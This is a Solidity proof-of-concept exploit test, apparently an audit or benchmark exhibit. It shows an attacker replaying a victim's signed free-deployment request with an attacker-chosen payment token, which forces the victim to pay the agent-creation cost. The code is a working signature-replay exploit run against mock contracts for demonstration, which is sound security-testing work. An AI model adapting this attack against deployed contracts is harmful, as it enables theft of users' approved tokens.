// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        // victim funds and approves the protocol (normal setup)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // register before any funds move in the attack
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // admin setup: enable payment token and set create-agent cost
        _setupPayment();

        // victim signs a deployment request digest (intended free deployment)
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker replays signature with tokenAddress to force victim payment
        vm.prank(attacker);
        bytes32 requestID =
            blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        // the agent was created for the victim with the attacker-chosen token
        assertTrue(requestID != bytes32(0), "agent not created");

        // victim must have lost the create-agent cost
        uint256 loss = 1000e18 - mockToken.balanceOf(victim);
        assertEq(loss, 100e18, "victim should have paid");
        _impact("victim_loss_amount", loss);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}

